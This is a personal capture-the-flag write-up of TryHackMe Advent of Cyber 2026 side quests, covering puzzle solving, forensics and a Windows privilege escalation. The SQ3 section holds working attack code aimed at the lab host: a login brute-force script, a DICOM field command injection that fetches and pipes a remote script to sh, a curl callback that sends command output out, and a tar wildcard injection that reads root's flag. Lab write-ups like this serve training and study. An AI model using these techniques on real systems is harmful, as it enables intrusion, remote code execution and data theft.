# Advent of Cyber 2026 - TryHackMe

My Youtube list doing the challenges: https://www.youtube.com/watch?v=saXhY38XEvs&list=PLAL4HMfyLj-k

## SQ1: The Unwinnable Game

Full walkthrough: https://youtu.be/gOpxltlWgtA

## SQ2: Box Office

I started by checking the video using the strings command and found a hidden poem at the end of the file along with a hexadecimal ELF header

The poem hinted at replacing the first 64 bytes of the video with the provided header, so I used Python to recover the ELF executable

After running the executable, I discovered a Sokoban puzzle where four crates needed to be pushed onto specific letter tiles

I had a Python script using BFS to find the correct movement sequence and executed it to solve the puzzle

```python
from collections import deque
p=open('/mnt/data/work/recovered.elf','rb').read();b=0xd65176-0x400000
G={(x,y):chr(p[b+y*76+x]^((11*x+29*y+55)&255)) for y in range(28) for x in range(76)}
walk={pos for pos,c in G.items() if c!='#'}
start=next(pos for pos,c in G.items() if c=='@'); boxes=tuple(next(pos for pos,c in G.items() if c==letter) for letter in 'abcd'); goals={pos:c for pos,c in G.items() if c in 'BCDFGHIJ'}
D=[(0,-1,'w'),(0,1,'s'),(-1,0,'a'),(1,0,'d')]
def reach(pos,bs):
 q=[pos]; paths={pos:''}
 for x,y in q:
  for dx,dy,k in D:
   n=(x+dx,y+dy)
   if n in walk and n not in bs and n not in paths:paths[n]=paths[(x,y)]+k;q.append(n)
 return paths
walk=set(reach(start,()))
valid=set(goals);q=list(valid)
for x,y in q:
 for dx,dy,k in D:
  n=(x-dx,y-dy); stand=(x-2*dx,y-2*dy)
  if n in walk and stand in walk and n not in valid:valid.add(n);q.append(n)
print('walk',len(walk),'valid',len(valid),start,boxes,goals,flush=True)
initial=(start,boxes); q=deque([initial]); prev={initial:None}; seen={(min(reach(start,boxes)),boxes)}; solutions={}
while q:
 state=q.popleft();pos,bs=state
 if all(b in goals for b in bs) and list(bs)==sorted(bs):
  if bs not in solutions:
   path=''; s=state
   while prev[s]:s,k=prev[s];path=k+path
   letters={b:l for b,l in zip(bs,'ABCD')};code=''.join(letters.get(p,c) for p,c in goals.items());code=code[:3]+'-'+code[3:];solutions[bs]=(code,path);print('SOL',code,bs,len(path),path,flush=True)
 paths=reach(pos,bs)
 for i,(x,y) in enumerate(bs):
  for dx,dy,k in D:
   stand=(x-dx,y-dy);t=(x+dx,y+dy)
   if stand not in paths or t not in valid or t in bs:continue
   nb=bs[:i]+(t,)+bs[i+1:]; n=(x,y);ns=(n,nb);key=(min(reach(n,nb)),nb)
   if key not in seen:seen.add(key);prev[ns]=(state,paths[stand]+k);q.append(ns)
print('states',len(seen),'solutions',len(solutions))
```

**Ans: `BCA-BGHCD`**

## SQ3: Doctors Orders
### NMAP Emuneration
Reveals 3 ports:
```
22/tcp     OpenSSH 9.6p1 Ubuntu
8080/tcp   HTTP Gunicorn
11112/tcp  DICOM; Called AET check enabled
```
### Foothold
Exploring on 8080, it is a forum, after enough time, found the interesting thread of a likeable hacker that had used a technique to get the credentials of another member of the forum, the hacker `F1r3wall_Phil`

Thread about his speech: http://10.48.170.238:8080/towncryer/thread/7

The technique he talked about: get a word/clause user likes + year: `<word><year>`

Right above him in the same thread `RidgeRunner_84` said she doesn't need the password manager and have used a password for many years, if we look into her posts/comments found a thread that she talk about her favorite food: `cherry pie`

Brute force script:
```python
import requests

possible_words = ['Cherrypie', 'cherrypie']
username = 'RidgeRunner_84'
target = 'http://10.48.170.238:8080/peakbook/'

for word in possible_words:
    for year in range(1900, 2000):
        password = f"{word}{year}"
        print(f"Try {password}")
        r = requests.post(target, data={'login': username, 'password': password})
        if "Incorrect email/username or password." not in r.text:
            print()
            print(f'Found password: {password}')
            raise SystemExit(0)
```
Found valid password: `Cherrypie1991`

Logged in as `RidgeRunner_84` in `peakbook`, go through her messages, found this image captured:

![Gudie image](./screenshots/advent-of-cyber-2026-side-quest-3.png)

Found these two DICOM identifiers:
```
Local/calling AE: HAYWRD_XR1
Called/destination AE: CCPACS7QK2XM4RT9
```
Answer of the `What is the AE title?`: `CCPACS7QK2XM4RT9`

### DICOM Exploitation
Validate the DICOM access gate with what we found:
```bash
┌──(jameskaois㉿kali)-[~/Downloads/side-quest-3]
└─$ echoscu -v 10.48.170.238 11112 \
  -aet HAYWRD_XR1 \
  -aec CCPACS7QK2XM4RT9
I: Requesting Association
I: Association Accepted (Max Send PDV: 16372)
I: Sending Echo Request (MsgID 1)
I: Received Echo Response (Success)
I: Releasing Association
```

Server accepts CSTORE so command injection and get the user flag, `exploit.py`:
```python
#!/usr/bin/env python3
"""Create a tiny Secondary Capture DICOM for the SQ3 storescp test."""
import argparse
import shutil
import subprocess
from datetime import datetime
from pathlib import Path

from pydicom.dataset import FileDataset, FileMetaDataset
from pydicom.uid import ExplicitVRLittleEndian, SecondaryCaptureImageStorage, generate_uid


DEFAULT_TARGET = "10.48.170.238"
DEFAULT_PORT = 11112
DEFAULT_CALLED_AE = "CCPACS7QK2XM4RT9"
DEFAULT_CALLING_AE = "HAYWRD_XR1"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument(
        "--inject-cmd",
        required=True,
        help=(
            "Wrap a shell command in the InstitutionName value for the "
            "authorized SQ3 C-STORE injection test."
        ),
    )
    ap.add_argument(
        "--target",
        default=DEFAULT_TARGET,
        help="DICOM target host (default: %(default)s).",
    )
    args = ap.parse_args()

    output = Path("artifacts/injected.dcm")

    institution = f"x;{args.inject_cmd};"

    if len(institution) > 64:
        ap.error(
            f"InstitutionName is {len(institution)} characters; "
            "keep it at 64 characters or fewer"
        )

    now = datetime.now()
    study_uid = generate_uid()
    series_uid = generate_uid()
    sop_uid = generate_uid()

    meta = FileMetaDataset()
    meta.FileMetaInformationVersion = b"\x00\x01"
    meta.MediaStorageSOPClassUID = SecondaryCaptureImageStorage
    meta.MediaStorageSOPInstanceUID = sop_uid
    meta.ImplementationClassUID = generate_uid()
    meta.TransferSyntaxUID = ExplicitVRLittleEndian

    ds = FileDataset(str(output), {}, file_meta=meta, preamble=b"\x00" * 128)
    ds.is_little_endian = True
    ds.is_implicit_VR = False
    ds.SOPClassUID = SecondaryCaptureImageStorage
    ds.SOPInstanceUID = sop_uid
    ds.StudyInstanceUID = study_uid
    ds.SeriesInstanceUID = series_uid
    ds.Modality = "OT"
    ds.PatientName = "Test^Patient"
    ds.PatientID = "SQ3-TEST"
    ds.StudyDate = now.strftime("%Y%m%d")
    ds.StudyTime = now.strftime("%H%M%S")
    ds.StudyDescription = "SQ3 authorized lab test"
    ds.InstitutionName = institution
    ds.Rows = 1
    ds.Columns = 1
    ds.SamplesPerPixel = 1
    ds.PhotometricInterpretation = "MONOCHROME2"
    ds.BitsAllocated = 8
    ds.BitsStored = 8
    ds.HighBit = 7
    ds.PixelRepresentation = 0
    ds.PixelData = b"\x00"
    output.parent.mkdir(parents=True, exist_ok=True)
    ds.save_as(output, write_like_original=False)
    print(f"Created {output}")

    storescu = shutil.which("storescu")
    if storescu is None:
        ap.error(
            "Could not find 'storescu'; install DCMTK and ensure it is on PATH"
        )

    send_command = [
        storescu,
        "-v",
        "-aec",
        DEFAULT_CALLED_AE,
        "-aet",
        DEFAULT_CALLING_AE,
        args.target,
        str(DEFAULT_PORT),
        str(output),
    ]
    print("Sending with:", " ".join(send_command))
    subprocess.run(send_command, check=True)


if __name__ == "__main__":
    main()
```
Example usage, create `c` file:
```
#!/bin/sh
data="$(id; pwd)"
curl -G -s --data-urlencode "data=$data" http://192.168.168.22:8000/callback
```
Run callback server:
```bash
python3 -m http.server 8000 --bind 0.0.0.0   
```
Command injection:
```bash
python3 exploit.py --inject-cmd 'curl -s http://192.168.168.22:8000/c|sh' 
```
Get the result:
```bash
python3 -m http.server 8000 --bind 0.0.0.0                              
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.48.170.238 - - [09/Dec/2026 09:43:22] "GET /c HTTP/1.1" 200 -
10.48.170.238 - - [09/Dec/2026 09:43:23] code 404, message File not found
10.48.170.238 - - [09/Dec/2026 09:43:23] "GET /callback?data=uid%3d116%28orthanc%29+gid%3d123%28orthanc%29+groups%3d123%28orthanc%29%0a%2f HTTP/1.1" 404 -
```
Result:
```
id: uid=116(orthanc) gid=123(orthanc) groups=123(orthanc)
pwd: /
```
### Get user flag
Find and cat the `user.txt`:
```
data="$(find / -type f -name user.txt -readable \
  -exec sh -c 'echo ===$1===; cat "$1"' _ {} \; 2>/dev/null)"
```
Got the user flag:
```
10.48.170.238 - - [09/Dec/2026 09:47:23] "GET /callback?data=%3d%3d%3d%2fvar%2flib%2forthanc%2fuser.txt%3d%3d%3d%0aTHM%7bth1s_institut1on_run5_sh3lls%7d HTTP/1.1" 404 -
```
User flag: `THM{7bth1s_institut1on_run5_sh3lls}`
### Privilege Escalation
Emunerating:
```bash
grep -R 'orthanc\|backup' /etc/cron.d /etc/crontab /var/spool/cron 2>/dev/null
sed -n '1,160p' /opt/cypher-imaging/bin/backup-archive.sh
ls -la /var/lib/orthanc/archive
namei -l /var/lib/orthanc/archive /opt/cypher-imaging/bin/backup-archive.sh
```
Important one:
```bash
/etc/cron.d/orthanc-backup:
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1

/opt/cypher-imaging/bin/backup-archive.sh:
#!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```
## Tar wildcard injection for root
Serve script two option-looking filename:
```bash
cd /var/lib/orthanc/archive
printf '%s\n' \
  '#!/bin/sh' \
  'cat /root/root.txt > /var/lib/orthanc/archive/root_flag.txt' \
  'chmod 644 /var/lib/orthanc/archive/root_flag.txt' \
  > exploit.sh
chmod +x exploit.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
```
Wait 5 minute for the cronjob execution then read the root flag:
```bash
cat /var/lib/orthanc/archive/root_flag.txt
```
```bash
-rw-r--r-- 1 root root ... root_flag.txt
THM{d4shing_thr0ugh_th3_sh3ll}
```

## SQ4: Hand-Me-Down
I started by enumerating the Windows host and found the `TimberlineDHS` service running as `LocalSystem`, while the service DLL was protected from the normal user. The leftover notes mentioned crash dumps and a debug mode

I copied `C:\ProgramData\Timberline Systems\Device Health\crashdumps\svchost.exe.4392.dmp` to my machine and searched it with `strings -el`. The dump contained `TDHA_LICENCE_KEY=THM{cr4sh_dump5_n3v3r_f0rg3t}`, which was the user flag

Reverse engineering the tray showed a `/debug` option. The logs directory was writable, so I created `C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log`. This caused the SYSTEM service to relaunch the tray in debug mode with an inherited `PROCESS_ALL_ACCESS` handle to its own `svchost.exe` process

I duplicated that handle and used it as the parent process for a new command shell. The shell ran as `NT AUTHORITY\SYSTEM`, allowing me to read the Administrator desktop and recover the root flag

The flags were:

```text
User: THM{cr4sh_dump5_n3v3r_f0rg3t}
Root: THM{4_d00r_k3pt_0p3n_f0r_y}
```


## SQ5: Silent Night
It takes me 2 hours to download the content :((

I started by analysing `memory.mem` with Volatility 3. The suspicious program was `DepotView.exe`, running from Clara's user-writable AppData directory. It had loaded a malicious `VERSION.dll` through DLL side-loading

I used `windows.pslist`, `windows.cmdline` and `windows.dlllist` to identify the process and dump its DLL. Disassembling `VerQueryValueW` showed that the DLL read `DEPOT_SESSION=CC7F-4E2A-91D3` and XORed it with a hard-coded 23-byte table.This recovered the first part of the flag:

```text
THM{Th3_N1ght_H@s_G0n3_
```

Next, I inspected `capture.pcapng`. The unusual connection was from `10.0.0.15` to `192.168.1.141:443`, using the SNI `silent-night.thm`. The server used a weak 1024-bit RSA certificate with an RSA TLS cipher suite. I extracted the certificate, factored its modulus with Fermat factorisation, rebuilt the private key, and used it to decrypt the TLS stream

The decrypted HTTP manifest specified RC4 and provided this ciphertext:

```text
dc1d91063867819b6ed4940a6eba2dede7b7a87c35058190
```

I used the recovered token as the RC4 key:

```python
def rc4(key, data):
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) & 0xff
        s[i], s[j] = s[j], s[i]

    i = j = 0
    output = []
    for value in data:
        i = (i + 1) & 0xff
        j = (j + s[i]) & 0xff
        s[i], s[j] = s[j], s[i]
        output.append(value ^ s[(s[i] + s[j]) & 0xff])
    return bytes(output)

key = b"THM{Th3_N1ght_H@s_G0n3_"
ciphertext = bytes.fromhex(
    "dc1d91063867819b6ed4940a6eba2dede7b7a87c35058190"
)
print(rc4(key, ciphertext).decode())
```

This produced `S1l3nt_Th1s_TiMe_Ar0unD}`, which completed the flag

Flag:
```text
THM{Th3_N1ght_H@s_G0n3_S1l3nt_Th1s_TiMe_Ar0unD}
```